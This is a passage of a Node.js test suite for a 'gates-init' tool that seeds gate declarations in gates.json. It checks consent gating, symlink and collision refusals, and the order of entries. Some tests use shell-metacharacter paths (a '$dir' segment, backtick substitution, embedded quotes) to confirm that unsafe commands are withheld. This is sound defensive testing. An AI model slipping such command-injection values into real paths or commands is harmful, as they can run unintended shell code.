      mkdirSync(join(root, 'target', 'ai'), { recursive: true });
      writeFileSync(join(root, 'target', 'ai', '.workflow-version'), `${EXPECTED_WORKFLOW_VERSION}\n`);
      writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'fixture', scripts: { test: 'node --test' } }));
      symlinkSync(join(root, 'target'), join(root, 'docs'));
      const preview = quiet();
      assert.equal(main(['--cwd', root], preview), 1, preview.out.join('\n'));
      assert.match(preview.out.join('\n'), /symlink/, 'the STOP names the symlink');
      assert.match(preview.out.join('\n'), /docs/, 'the STOP names the component');
      const apply = quiet();
      assert.equal(main(['--cwd', root, '--apply'], apply), 1);
      assert.match(apply.out.join('\n'), /symlink/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

// ── the review-state candidate (locked decision) ─────────────────────────────────────

describe('gates-init — the review-state candidate keys on the slot the checker enforces', () => {
  const COUNCIL_ON_EXECUTION = { 'plan-execution': { review: 'council' } };

  it('offered when plan-execution.review declares reviewed/council; cmd is QUOTED and validates', () => {
    mkProject({ scripts: {}, config: COUNCIL_ON_EXECUTION });
    const { candidate } = reviewStateCandidate(cwd);
    assert.ok(candidate, 'the candidate must be offered');
    assert.equal(candidate.id, 'review-state');
    assert.match(candidate.cmd, /^node "[^"]*tools\/review-state\.mjs" --check$/, 'resolved + QUOTED path (spaces survive)');
    assert.deepEqual(validateDeclaration({ gates: [candidate] }), [candidate]);
  });

  it('a kit path with shell metacharacters is WITHHELD (loud note) — quoting must actually survive bash', () => {
    // The declared cmd runs via bash and becomes hook-auto-approvable: a `$`/backtick/`"`/backslash
    // inside double quotes still expands, so an unsafe path is refused, never offered wrongly-quoted.
    mkProject({ scripts: {}, config: COUNCIL_ON_EXECUTION });
    for (const evil of ['/tmp/kit$dir/tools/review-state.mjs', '/tmp/kit`x`/tools/review-state.mjs', '/tmp/ki"t/tools/review-state.mjs', '/tmp/kit\\dir/tools/review-state.mjs']) {
      const r = reviewStateCandidate(cwd, { reviewStateTool: evil });
      assert.equal(r.candidate, null, `unsafe path must be withheld: ${evil}`);
      assert.ok(r.note && /by hand/i.test(r.note), 'the withhold is stated with the hand-add recovery');
    }
    const spaced = reviewStateCandidate(cwd, { reviewStateTool: '/tmp/my kit dir/tools/review-state.mjs' });
    assert.ok(spaced.candidate, 'a path with spaces is exactly what the quoting is FOR — still offered');
    assert.equal(spaced.candidate.cmd, 'node "/tmp/my kit dir/tools/review-state.mjs" --check');
  });

  it('NEVER offered on a solo config, a council-on-plan-authoring-ONLY config, or a missing config', () => {
    mkProject({ scripts: {}, config: { 'plan-authoring': { review: 'council' }, 'plan-execution': { review: 'solo' } } });
    assert.equal(reviewStateCandidate(cwd).candidate, null, 'plan-authoring council must not trigger the offer');
    rmSync(join(cwd, 'docs', 'ai', 'orchestration.json'));
    assert.equal(reviewStateCandidate(cwd).candidate, null, 'no config → no candidate');
  });

  it('a malformed config → no candidate + a loud note (never a crash, never a silent skip)', () => {
    mkProject({ scripts: {} });
    writeFileSync(join(cwd, 'docs', 'ai', 'orchestration.json'), '{ bad');
    const r = reviewStateCandidate(cwd);
    assert.equal(r.candidate, null);
    assert.ok(r.note, 'the skip is stated');
  });
});

// ── the coverage-check candidate (D3(a)) — same conditional rule, the core-pair sibling ───────
describe('gates-init — the coverage-check candidate keys on the same slot (D3(a))', () => {
  const COUNCIL_ON_EXECUTION = { 'plan-execution': { review: 'council' } };

  it('offered when plan-execution.review declares reviewed/council; cmd is QUOTED and validates', () => {
    mkProject({ scripts: {}, config: COUNCIL_ON_EXECUTION });
    const { candidate } = coverageCheckCandidate(cwd);
    assert.ok(candidate, 'the candidate must be offered');
    assert.equal(candidate.id, 'coverage-check');
    assert.match(candidate.cmd, /^node "[^"]*tools\/coverage-check\.mjs" --check$/, 'resolved + QUOTED path (spaces survive)');
    assert.deepEqual(validateDeclaration({ gates: [candidate] }), [candidate]);
  });

  it('a kit path with shell metacharacters is WITHHELD (loud note)', () => {
    mkProject({ scripts: {}, config: COUNCIL_ON_EXECUTION });
    const r = coverageCheckCandidate(cwd, { coverageCheckTool: '/tmp/kit$dir/tools/coverage-check.mjs' });
    assert.equal(r.candidate, null);
    assert.ok(r.note && /by hand/i.test(r.note), 'the withhold is stated with the hand-add recovery');
  });

  it('NEVER offered on a solo config or a council-on-plan-authoring-ONLY config', () => {
    mkProject({ scripts: {}, config: { 'plan-authoring': { review: 'council' }, 'plan-execution': { review: 'solo' } } });
    assert.equal(coverageCheckCandidate(cwd).candidate, null);
  });

  it('buildOffer appends coverage-check LAST — a whole-offer apply is final-ready by construction', () => {
    mkProject({ scripts: { test: 'node --test' }, config: COUNCIL_ON_EXECUTION });
    const ids = buildOffer(cwd).entries.map((e) => e.id);
    assert.equal(ids[ids.length - 1], 'coverage-check');
  });
});

// ── preview (dry-run) behavior ────────────────────────────────────────────────────────

describe('gates-init — preview is the default and writes NOTHING', () => {
  it('dry-run leaves an existing gates.json byte-identical and prints the derived entries + the trust-chain disclosure', () => {
    mkProject({ scripts: { test: 'node --test' }, gates: { _README: 'mine', gates: [{ id: 'own', title: 'Own', cmd: 'true' }] } });
    const before = gatesRaw();
    const io = quiet();
    const code = main(['--cwd', cwd], io);
    assert.equal(code, 0);
    assert.equal(gatesRaw(), before, 'dry-run must be byte-identical');
    const text = io.out.join('\n');
    assert.ok(text.includes(NPM_EXEC(PRODUCER_BODY)), 'the preview names the derived exec cmd');
    assert.ok(text.includes(TRUST_CHAIN_DISCLOSURE), 'the preview carries the trust-chain disclosure');
    assert.match(text, /auto-approves byte-exact declared gate commands/, 'the hook implication is stated');
    assert.match(text, /two separate yeses/, 'the two-consent boundary is stated');
    // The consent step must print a RUNNABLE apply command (this tool has no bin and no mode token).
    assert.match(text, /node "[^"]*gates-init\.mjs" --cwd "[^"]*" --apply/, 'the apply hint is the real invocation');
    assert.doesNotMatch(text, /(^|\s)gates-init --apply/, 'never a bare non-runnable gates-init command');
  });

  it('a dry-run with --only prints an apply hint carrying EXACTLY those --only flags (the hint never widens the previewed consent)', () => {
    mkProject({ scripts: { test: 'node --test', lint: 'eslint .' } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--only', 'test'], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /--apply --only test(\s|$)/, 'the hint carries the previewed subset');
    assert.doesNotMatch(text, /--only lint/, 'nothing outside the previewed subset');
    assert.doesNotMatch(text, /\[--only <id>\]/, 'no generic placeholder when the subset is explicit');
  });

  it('a cwd with double-quote-unsafe metacharacters gets a SAFE generic apply hint, never a broken quoted command', () => {
    const evil = mkdtempSync(join(tmpdir(), 'gates-init-$evil-'));
    try {
      mkdirSync(join(evil, 'docs', 'ai'), { recursive: true });
      writeFileSync(join(evil, 'docs', 'ai', '.workflow-version'), `${EXPECTED_WORKFLOW_VERSION}\n`);
      writeFileSync(join(evil, 'package.json'), JSON.stringify({ scripts: { test: 'node --test' } }));
      placeKitCommand(evil);
      const io = quiet();
      assert.equal(main(['--cwd', evil, '--dry-run'], io), 0);
      const text = io.out.join('\n');
      assert.match(text, /re-run this same command with --apply/, 'the fallback hint is generic and safe');
      assert.ok(!/node "[^"]*\$[^"]*"/.test(text), 'no double-quoted $-carrying path is ever printed as a command');
    } finally {
      rmSync(evil, { recursive: true, force: true });
    }
  });

  it('docs/ai presence is required on EVERY run — a dry-run outside a deployment is a STOP', () => {
    writeFileSync(join(cwd, 'package.json'), JSON.stringify({ scripts: { test: 'node --test' } }));
    const io = quiet();
    const code = main(['--cwd', cwd], io);
    assert.equal(code, 1, 'no docs/ai → precondition STOP even on dry-run');
    assert.match(io.out.join('\n'), /docs\/ai/, 'the STOP names the missing deployment');
  });
});

// ── apply behavior (append-only, consented subset, atomic discipline) ─────────────────

describe('gates-init — --apply appends exactly the consented entries', () => {
  it('appends the --only subset after the existing entries; existing entries stay unmodified; result validates', () => {
    const own = { id: 'own', title: 'Own', cmd: 'true' };
    mkProject({ scripts: { test: 'node --test', lint: 'eslint .', build: 'vite build' }, gates: { _README: 'mine', gates: [own] } });
    const io = quiet();
    const code = main(['--cwd', cwd, '--apply', '--only', 'test', '--only', 'lint'], io);
    assert.equal(code, 0, io.out.join('\n'));
    const { gates } = loadDeclaration(cwd);
    assert.deepEqual(gates[0], own, 'the existing entry is preserved verbatim, first');
    assert.deepEqual(gates.map((g) => g.id), ['own', 'test', 'lint'], 'exactly the consented subset appended, in offer order');
    assert.equal(JSON.parse(gatesRaw())._README, 'mine', 'the authored _README is preserved');
    assert.deepEqual(readdirSync(join(cwd, 'docs', 'ai')).filter((f) => f.endsWith('.tmp')), [], 'no leftover tmp');
  });

  it('a missing gates.json is seeded from the kit template (_README present) + the consented entries', () => {
    mkProject({ scripts: { test: 'node --test' } });
    const io = quiet();
    const code = main(['--cwd', cwd, '--apply'], io);
    assert.equal(code, 0, io.out.join('\n'));
    const parsed = JSON.parse(gatesRaw());
    assert.equal(typeof parsed._README, 'string', 'the seeded file carries the template _README');
    assert.deepEqual(loadDeclaration(cwd).gates.map((g) => g.id), ['test']);
  });

  it('an id collision is REFUSED loudly; the file stays byte-identical', () => {
    mkProject({ scripts: { test: 'node --test' }, gates: { gates: [{ id: 'test', title: 'Mine', cmd: 'true' }] } });
    const before = gatesRaw();
    const io = quiet();
    const code = main(['--cwd', cwd, '--apply'], io);
    assert.equal(code, 1, 'a collision is a precondition failure');
    assert.match(io.out.join('\n'), /collision|already declared/i);
    assert.equal(gatesRaw(), before, 'the declaration is untouched on refusal');
  });

  it('a MALFORMED existing declaration is a STOP — never written over', () => {
    mkProject({ scripts: { test: 'node --test' }, gates: '{ not json' });
    const before = gatesRaw();
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply'], io), 1);
    assert.equal(gatesRaw(), before);
  });

  it('the stamp gate holds on --apply ONLY: a missing/foreign stamp blocks apply but not the preview', () => {
    mkProject({ scripts: { test: 'node --test' }, stamp: '9.9.9' });
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0, 'preview works on any deployment');
    assert.equal(main(['--cwd', cwd, '--apply'], quiet()), 1, 'apply is deployment-stamp-gated');
  });

  it('a SYMLINKED gates.json leaf is a STOP — the link target is untouched (the atomic-core discipline)', () => {
    mkProject({ scripts: { test: 'node --test' } });
    const target = join(cwd, 'elsewhere.json');
    writeFileSync(target, 'SECRET');
    symlinkSync(target, join(cwd, GATES_REL));
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply'], io), 1);
    assert.match(io.out.join('\n'), /symlink/);
    assert.equal(readFileSync(target, 'utf8'), 'SECRET');
  });

  it('--only with an unknown id is a usage error (exit 2), nothing written', () => {
    mkProject({ scripts: { test: 'node --test' }, gates: { gates: [] } });
    const before = gatesRaw();
    assert.equal(main(['--cwd', cwd, '--apply', '--only', 'nope'], quiet()), 2);
    assert.equal(gatesRaw(), before);
  });

  it('mixed --dry-run --apply is a usage error (exit 2) — a consent-gated writer never lets the later flag win silently', () => {
    mkProject({ scripts: { test: 'node --test' } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--dry-run', '--apply'], io), 2);
    assert.equal(main(['--cwd', cwd, '--apply', '--dry-run'], quiet()), 2, 'order must not matter');
    assert.match(io.out.join('\n'), /--dry-run.*--apply|--apply.*--dry-run/, 'the error names the conflict');
    assert.equal(readdirSync(join(cwd, 'docs', 'ai')).includes('gates.json'), false, 'nothing written on the conflict');
  });

  it('--only typos are loud in BOTH paths: dry-run rejects too, and an empty offer never masks the typo', () => {
    mkProject({ scripts: { test: 'node --test' } });
    const dry = quiet();
    assert.equal(main(['--cwd', cwd, '--only', 'nope'], dry), 2, 'a dry-run --only typo is a usage error, never a silent filter');
    assert.match(dry.out.join('\n'), /nope/, 'the error names the unknown id');
    assert.match(dry.out.join('\n'), /offered/i, 'the error lists what IS offered');
    // An empty offer + a --only typo must fail as usage, not return the silent "nothing to offer".
    mkdirSync(join(cwd, 'empty', 'docs', 'ai'), { recursive: true });
    writeFileSync(join(cwd, 'empty', 'docs', 'ai', '.workflow-version'), `${EXPECTED_WORKFLOW_VERSION}\n`);
    writeFileSync(join(cwd, 'empty', 'package.json'), JSON.stringify({ scripts: { dev: 'x' } }));
    const io = quiet();
    assert.equal(main(['--cwd', join(cwd, 'empty'), '--apply', '--only', 'test'], io), 2);
    assert.doesNotMatch(io.out.join('\n'), /nothing to offer/, 'the typo is not masked by the empty-offer success');
  });

  it('zero derived entries → a plain nothing-to-offer report, exit 0, no write', () => {
    mkProject({ scripts: { dev: 'x', start: 'x' } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply'], io), 0);
    assert.match(io.out.join('\n'), /nothing to offer|no seedable/i);
    assert.equal(readdirSync(join(cwd, 'docs', 'ai')).includes('gates.json'), false, 'no file scattered');
  });
});

// ── structural invariants ─────────────────────────────────────────────────────────────

describe('gates-init — import direction + tier absence (structural)', () => {
  it('run-gates.mjs (the runner) never imports the fill preview — the preview imports the validator, not the reverse', () => {
    const src = readFileSync(join(HERE, 'run-gates.mjs'), 'utf8');
    assert.ok(!/from\s+['"][^'"]*gates-init/.test(src), 'run-gates.mjs must not import gates-init (the runner WRITES NOTHING)');
  });

  it('the procedures module (read-only advisor) never imports the fill preview nor the atomic-write core', () => {
    const files = readdirSync(join(HERE, 'procedures'), { recursive: true, withFileTypes: true })
      .filter((entry) => entry.isFile() && entry.name.endsWith('.mjs') && !entry.name.endsWith('.test.mjs'));
    assert.ok(files.length > 0, 'the procedures module must contain non-test sources');
    const sources = files.map((entry) => readFileSync(join(entry.parentPath, entry.name), 'utf8'));
    for (const mod of ['gates-init', 'atomic-write']) {
      assert.ok(
        sources.every((src) => !new RegExp(`from\\s+['"][^'"]*${mod}`).test(src) && !new RegExp(`import\\(\\s*['"][^'"]*${mod}`).test(src)),
        `the procedures module must not import ${mod} (read-only invariant)`,
      );
    }
  });

  it('the fill preview is OUTSIDE every velocity tier — a consent-per-run writer is never pre-approved', () => {
    for (const rel of KIT_WRITER_PREVIEW_TOOLS) {
      assert.ok(!rel.includes('gates-init'), `gates-init must not be in KIT_WRITER_PREVIEW_TOOLS (found ${rel})`);
    }
    for (const entry of UNIVERSAL_READONLY_ALLOWLIST) {
      assert.ok(!String(entry).includes('gates-init'), `gates-init must not appear in the core allowlist (${entry})`);
    }
  });

  it('the offer composes script entries + the conditional core-pair candidates (buildOffer)', () => {
    mkProject({ scripts: { test: 'node --test' }, config: { 'plan-execution': { review: 'council' } } });
    const offer = buildOffer(cwd);
    assert.deepEqual(offer.entries.map((e) => e.id), ['test', 'review-state', 'coverage-check']);
    const preview = formatPreview(offer);
    assert.ok(preview.includes(TRUST_CHAIN_DISCLOSURE));
  });
});

// ── refusal / degradation branches ────────────────────────────────────────────────────

describe('gates-init — refusal and degradation branches', () => {
  it('--help prints the usage and exits 0; an unknown argument is a loud usage error', () => {
    const io = quiet();
    assert.equal(main(['--help'], io), 0);
    assert.match(io.out.join('\n'), /gates-init/);
    const io2 = quiet();
    assert.equal(main(['--bogus'], io2), 2);
    assert.match(io2.out.join('\n'), /unknown argument/);
  });

  it('NO package.json at all: an honest empty offer, never a crash', () => {
    mkdirSync(join(cwd, 'docs', 'ai'), { recursive: true });
    writeFileSync(join(cwd, 'docs', 'ai', '.workflow-version'), `${EXPECTED_WORKFLOW_VERSION}\n`);
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    assert.match(io.out.join('\n'), /nothing to offer/);
  });

  it('a MALFORMED orchestration.json degrades the coverage-check candidate to a stated note', () => {
    mkProject({ scripts: { test: 'node --test' } });
    writeFileSync(join(cwd, 'docs', 'ai', 'orchestration.json'), '{ not json');
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    assert.match(io.out.join('\n'), /coverage-check candidate was not evaluated/);
  });

  it('a parseable-but-INVALID existing declaration is a loud apply STOP (never written over)', () => {
    mkProject({ scripts: { test: 'node --test' }, gates: { gates: [{ id: 42 }] } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply'], io), 1);
    assert.match(io.out.join('\n'), /fix it by hand/);
  });

  it('an unreadable bundled template is a loud apply STOP naming the broken install', () => {
    mkProject({ scripts: { test: 'node --test' } });
    const io = quiet();
    const code = main(['--cwd', cwd, '--apply'], { ...io, readTemplate: () => { throw new Error('injected'); } });
    assert.equal(code, 1);
    assert.match(io.out.join('\n'), /kit install is incomplete/);
  });

  it('a MISSING deployment stamp gates --apply (the preview stays available)', () => {
    mkProject({ scripts: { test: 'node --test' }, stamp: null });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply'], io), 1);
    assert.match(io.out.join('\n'), /absent/);
    const io2 = quiet();
    assert.equal(main(['--cwd', cwd], io2), 0, 'the preview works on any deployment');
  });
});

// ── Phase 2 (flow Plan 3): the flow-check candidate + the checker TRIO under a flow block (P21) ──
import { flowCheckCandidate } from './gates-init.mjs';

describe('gates-init — the checker TRIO under a flow block (P21)', () => {
  it('a flow block + a SOLO recipe offers the full TRIO — the internal-only arm runs INSIDE review-state, so flow-check alone would arm half the surface', () => {
    mkProject({ scripts: { test: 'node --test' }, config: { 'plan-execution': { review: 'solo' }, flow: { schema: 1 } } });
    const offer = buildOffer(cwd);
    assert.deepEqual(offer.entries.map((e) => e.id), ['test', 'review-state', 'flow-check', 'coverage-check']);
  });

  it('a flow block + council offers the TRIO with coverage-check declared LAST', () => {
    mkProject({ scripts: { test: 'node --test' }, config: { 'plan-execution': { review: 'council' }, flow: { schema: 1 } } });
    const offer = buildOffer(cwd);
    assert.deepEqual(offer.entries.map((e) => e.id), ['test', 'review-state', 'flow-check', 'coverage-check']);
    assert.equal(offer.entries[offer.entries.length - 1].id, 'coverage-check');
  });

  it('no flow block: the candidate set stays the existing pair — flow-check never appears', () => {
    mkProject({ scripts: { test: 'node --test' }, config: { 'plan-execution': { review: 'council' } } });
    const offer = buildOffer(cwd);
    assert.deepEqual(offer.entries.map((e) => e.id), ['test', 'review-state', 'coverage-check']);
  });

  it('a DQ-unsafe flow-check tool path is WITHHELD with a loud note, never offered wrongly', () => {
    mkProject({ config: { 'plan-execution': { review: 'council' }, flow: { schema: 1 } } });
    const r = flowCheckCandidate(cwd, { flowCheckTool: '/tmp/has"quote/flow-check.mjs' });
    assert.equal(r.candidate, null);
    assert.match(r.note, /withheld/);
  });
});

// ── Phase 1.2: the producer is wired for the ONE self-contained suite body ────────────
import { findUnmetProducerRefs } from './run-gates.mjs';
import { coverageDeclarationDefects } from './gates-declaration.mjs';

const COUNCIL = { 'plan-execution': { review: 'council' } };

describe('gates-init — the offered suite entry PRODUCES the lcov the checker reads', () => {
  it('a node --test offer entry is a producer; every other allowlist suite body is emitted unchanged and is not', () => {
    mkProject({ scripts: { test: 'node --test', 'test:vitest': 'vitest run', 'test:jest': 'jest', lint: 'eslint .' } });
    const entries = deriveScriptEntries(cwd);
    const cmdOf = (id) => entries.find((e) => e.id === id).cmd;
    assert.equal(matchesCoverageProducer(cmdOf('test')), true, 'the node --test entry carries the reporters');
    assert.equal(cmdOf('test-vitest'), NPM_EXEC('vitest run'), 'a vitest body is emitted verbatim (no speculative coverage flags)');
    assert.equal(matchesCoverageProducer(cmdOf('test-vitest')), false);
    assert.equal(matchesCoverageProducer(cmdOf('test-jest')), false);
    assert.equal(matchesCoverageProducer(cmdOf('lint')), false);
  });

  it('the offered producer cmd names no producer variable: the command itself refuses an unset AW_GIT_DIR (spec kit-command)', () => {
    mkProject({ scripts: { test: 'node --test' } });
    const gates = deriveScriptEntries(cwd);
    assert.equal(gates[0].cmd, NPM_EXEC(PRODUCER_BODY));
    for (const injected of [[], ['AW_GIT_DIR'], ['AW_GIT_DIR', 'AW_LCOV_FILE']]) assert.deepEqual(findUnmetProducerRefs(gates, injected), [], injected.join(','));
  });

  it('the offered entry title names the added reporters — the offer never understates what it declares', () => {
    mkProject({ scripts: { test: 'node --test' } });
    assert.match(deriveScriptEntries(cwd)[0].title, /lcov/i);
  });
});

// ── Phase 1.3: no checker without a producer — withheld in the offer, refused at write time ──

describe('gates-init — the source-size candidate renders under one safety rule', () => {
  const SS_AUTHORED = {
    _README: 'fixture', schema: 1, defaults: { maxLines: 400, maxLineBytes: 1000 },
    roots: ['src'], exclude: [], extensions: ['.mjs'],
  };
  const withPractice = (config) => {
    mkProject({ scripts: {}, config: COUNCIL });
    writeFileSync(join(cwd, 'docs', 'ai', 'source-size.json'), JSON.stringify(config, null, 2));
  };

  it('the unminted recovery is a RUNNABLE command — resolved absolute path, the verb, its reason and an explicit --cwd', () => {
    // The note is the reader's next keystroke. A bare tool name with no node, no path and no --cwd
    // is not a command they can run; naming a step they cannot take is the same as naming none.
    withPractice(SS_AUTHORED);
    const { note } = sourceSizeCandidate(cwd);
    assert.match(note, /node "\/[^"]*source-size-check\.mjs" --adopt --reason "initial adoption" --cwd "/, `runnable as printed: ${note}`);
  });

  it('a path that is DQ-safe but LINE-unsafe still withholds — one predicate, not two half-guards', () => {
    // U+2028 survives double-quoting and still breaks a line, so a guard that only screens shell
    // metacharacters lets it through into a declared gate cmd. Both halves are the same question.
    withPractice({ ...SS_AUTHORED, baseline: {}, aggregate: {} });
    const { candidate, note } = sourceSizeCandidate(cwd, { sourceSizeTool: '/kit/we ird/tools/source-size-check.mjs' });
    assert.equal(candidate, null, 'a cmd carrying a line separator must never reach a declaration');
    assert.equal(note.includes(' '), false, `and the note itself stays one line: ${JSON.stringify(note)}`);
  });

  it('an unrenderable path still tells the truth about the STATE — hand-declaring is advice only a MINTED record can take', () => {
    // The two withholds answer different questions and the reader can only act on one of them. Over
    // an unminted record a hand-declared gate is red on every run, so "declare it by hand" is not a
    // recovery there — it is the next failure, offered as the way out.
    withPractice(SS_AUTHORED);
    const unminted = sourceSizeCandidate(cwd, { sourceSizeTool: '/kit/we"ird/tools/source-size-check.mjs' });
    assert.equal(unminted.candidate, null);
    // ORDER is the assertion, not presence: hand-declaring is a legitimate SECOND step here, and a
    // FIRST one only over a minted record. What must never happen is the reader being sent to it
    // with nothing recorded yet.
    assert.match(unminted.note, /--adopt/, `an unminted record has to be minted first: ${unminted.note}`);
    assert.ok(
      unminted.note.indexOf('--adopt') < unminted.note.indexOf('declare the gate by hand'),
      `minting has to come first: ${unminted.note}`,
    );

    withPractice({ ...SS_AUTHORED, baseline: {}, aggregate: {} });
    const minted = sourceSizeCandidate(cwd, { sourceSizeTool: '/kit/we"ird/tools/source-size-check.mjs' });
    assert.equal(minted.candidate, null);
    assert.match(minted.note, /declare the gate by hand/, `over a minted record it is exactly the right advice: ${minted.note}`);
  });

  it('a MALFORMED practice config is a stated note, never a silent absence — and the offer carries it', () => {
    // The D-5 loud contract, from this consumer's side: a config the reader cannot parse must not
    // read as "no practice declared". Silence there would let a broken file look like a project that
    // simply never adopted, and the preview would move on without ever naming what it could not read.
    mkProject({ scripts: {}, config: COUNCIL });
    writeFileSync(join(cwd, 'docs', 'ai', 'source-size.json'), '{ not json');
    const { candidate, note } = sourceSizeCandidate(cwd);
    assert.equal(candidate, null, 'nothing is offered over a config that could not be read');
    assert.match(note, /unreadable/, note);
    assert.match(note, /not evaluated/, `it says what it did NOT do: ${note}`);
    assert.ok(buildOffer(cwd).notes.some((n) => n.includes('unreadable')), 'and the offer carries the note');
  });

  it('a declaration of nothing but the source-size gate is NOT a declared project gate', () => {
    // The source-size checker is the kit's own. Counting it as the user's project verification makes
    // the preview withhold the one sentence a bare deployment needs to read.
    mkProject({ scripts: {}, gates: { gates: [{ id: 'source-size', title: 'SS', cmd: `node "${join(HERE, 'source-size-check.mjs')}" --check` }] } });
    const notes = buildOffer(cwd).notes.join(' | ');
    assert.match(notes, /no project-verification gate/, notes);
    assert.match(notes, /none is declared either/, `the advice holds — nothing here verifies the project: ${notes}`);
  });
});

describe('gates-init — the coverage-check candidate is WITHHELD when nothing produces the lcov', () => {
  it('the vitest fixture (allowlisted body, no producer) is offered NO coverage-check and is told why by name', () => {
    mkProject({ scripts: { test: 'vitest run' }, config: COUNCIL });
    const offer = buildOffer(cwd);
    assert.deepEqual(offer.entries.map((e) => e.id), ['test', 'review-state'], 'the checker is not offered dead');
    const notes = offer.notes.join(' | ');
    assert.match(notes, /coverage-check/, 'the withheld candidate is named');
    assert.match(notes, /produce/i, 'the reason is the missing producer, not a generic skip');
  });

  it('a MARKER-carrying declared gate unlocks the checker offer too — the offer asks the ONE predicate', () => {
    // The foreign-suite case the marker exists for: nothing in the offer or the declaration matches
    // the closed cmd world, and the declaration says so itself. Without the marker this same
    // fixture is the withhold above.
    mkProject({
      scripts: { lint: 'eslint .' },
      config: COUNCIL,
      gates: { gates: [{ id: 'suite', title: 'S', cmd: 'pnpm vitest run --coverage', lcovProducer: true }] },
    });
    const offer = buildOffer(cwd);
    assert.deepEqual(offer.entries.map((e) => e.id), ['lint', 'review-state', 'coverage-check']);
    assert.ok(!offer.notes.some((n) => /withheld/.test(n)), `nothing is withheld over a declared producer: ${offer.notes.join(' | ')}`);
  });

  it('a producer already DECLARED by hand unlocks the checker offer — the rule reads the merged picture, not just the offer', () => {
    mkProject({
      scripts: { lint: 'eslint .' },
      config: COUNCIL,
      gates: { gates: [{ id: 'suite', title: 'S', cmd: `${PRODUCER_BODY} test/*.test.mjs` }] },
    });
    assert.deepEqual(buildOffer(cwd).entries.map((e) => e.id), ['lint', 'review-state', 'coverage-check']);
  });

  it('an UNREADABLE existing declaration is stated even when the offer is otherwise complete — the preview never promises a set --apply will refuse', () => {
    mkProject({ scripts: { test: 'node --test' }, config: COUNCIL, gates: '{ not json' });
    const offer = buildOffer(cwd);
    assert.ok(offer.entries.some((e) => e.id === 'coverage-check'), 'the offer itself is unaffected — the producer is present');
    const notes = offer.notes.join(' | ');
    assert.match(notes, /could not be read/, 'the unreadable declaration is named');
    assert.match(notes, /--apply will refuse/, 'and the consequence is stated');
    assert.equal(main(['--cwd', cwd, '--apply'], quiet()), 1, 'apply does refuse, exactly as the note said');
  });

  it('--apply --only coverage-check against a declaration with no producer is REFUSED and writes nothing', () => {
    mkProject({ scripts: { test: 'vitest run' }, config: COUNCIL });
    const io = quiet();
    assert.notEqual(main(['--cwd', cwd, '--apply', '--only', 'coverage-check'], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /coverage-check/, 'the refusal names the id');
    assert.match(text, /produce/i, 'the refusal carries the producer reason, never a bare "unknown id"');
    assert.equal(readdirSync(join(cwd, 'docs', 'ai')).includes('gates.json'), false, 'nothing written');
  });

  // D-8 REPLACES the former ordering-refusal characterization here. That test pinned the very defect
  // the placement rule removes: consenting to a producer on a declaration ending in the checker used
  // to be refused, so the only lane left was a hand edit. It now succeeds, in the one arrangement
  // that is correct.
  it('fill-places-entry-before-trailing-checker: a consented producer lands BEFORE the checker, and the result is still final-capable', () => {
    mkProject({
      scripts: { test: 'node --test' },
      config: COUNCIL,
      gates: {
        gates: [
          { id: 'review-state', title: 'RS', cmd: `node "${join(HERE, 'review-state.mjs')}" --check` },
          { id: 'coverage-check', title: 'CC', cmd: CANONICAL_CHECKER_CMD },
        ],
      },
    });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply', '--only', 'test'], io), 0, io.out.join('\n'));
    const { gates } = loadDeclaration(cwd);
    assert.deepEqual(gates.map((g) => g.id), ['review-state', 'test', 'coverage-check'], 'the producer landed before the trailing checker');
    assert.deepEqual(coverageDeclarationDefects(gates, cwd), [], 'the written declaration satisfies the coverage invariant');
    assert.equal(isFinalCapableDeclaration(gates, cwd), true, 'and --final would still accept it');
  });

  it('producer-still-precedes-checker: the placement is a MOVE of the insertion point, never of an existing entry', () => {
    const own = { id: 'own', title: 'Own', cmd: 'true' };
    mkProject({
      scripts: { test: 'node --test', lint: 'eslint .' },
      config: COUNCIL,
      gates: { gates: [own, { id: 'coverage-check', title: 'CC', cmd: CANONICAL_CHECKER_CMD }] },
    });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply', '--only', 'test', '--only', 'lint'], io), 0, io.out.join('\n'));
    const { gates } = loadDeclaration(cwd);
    assert.deepEqual(gates.map((g) => g.id), ['own', 'test', 'lint', 'coverage-check']);
    assert.deepEqual(gates[0], own, 'the pre-existing entry is byte-identical and still first');
    assert.equal(coverageProducerPrecedes(gates, gates.length - 1), true, 'a producer really does run before the checker now');
  });

  it('old-declarations-final-capability-unchanged: with no trailing checker the fill still appends, in offer order', () => {
    const own = { id: 'own', title: 'Own', cmd: 'true' };
    mkProject({ scripts: { test: 'node --test', lint: 'eslint .' }, gates: { gates: [own] } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply', '--only', 'test', '--only', 'lint'], io), 0, io.out.join('\n'));
    assert.deepEqual(loadDeclaration(cwd).gates.map((g) => g.id), ['own', 'test', 'lint'], 'unchanged behaviour where no checker trails');
  });

  it('fill-result-appended-alias-preserved: the result carries `placed` AND the deprecated `appended` alias, same array', () => {
    mkProject({ scripts: { test: 'node --test' } });
    const result = applyFill({ cwd, onlyIds: ['test'] });
    assert.deepEqual(result.placed, ['test']);
    assert.deepEqual(result.appended, result.placed, 'the alias carries the same ids — removing the field would be a BREAKING change');
  });

  it('a consented CHECKER is not smuggled in front of an existing one — the duplicate is refused by name', () => {
    mkProject({
      scripts: { test: 'node --test' },
      config: COUNCIL,
      gates: { gates: [{ id: 'suite', title: 'S', cmd: PRODUCER_BODY }, { id: 'coverage-check', title: 'CC', cmd: CANONICAL_CHECKER_CMD }] },
    });
    const before = gatesRaw();
    const io = quiet();
    // The offer's own checker candidate collides on the id first; either refusal is loud and writes
    // nothing — what must never happen is a second checker landing anywhere in the file.
    assert.notEqual(main(['--cwd', cwd, '--apply'], io), 0);
    assert.equal(gatesRaw(), before, 'the declaration is untouched');
  });

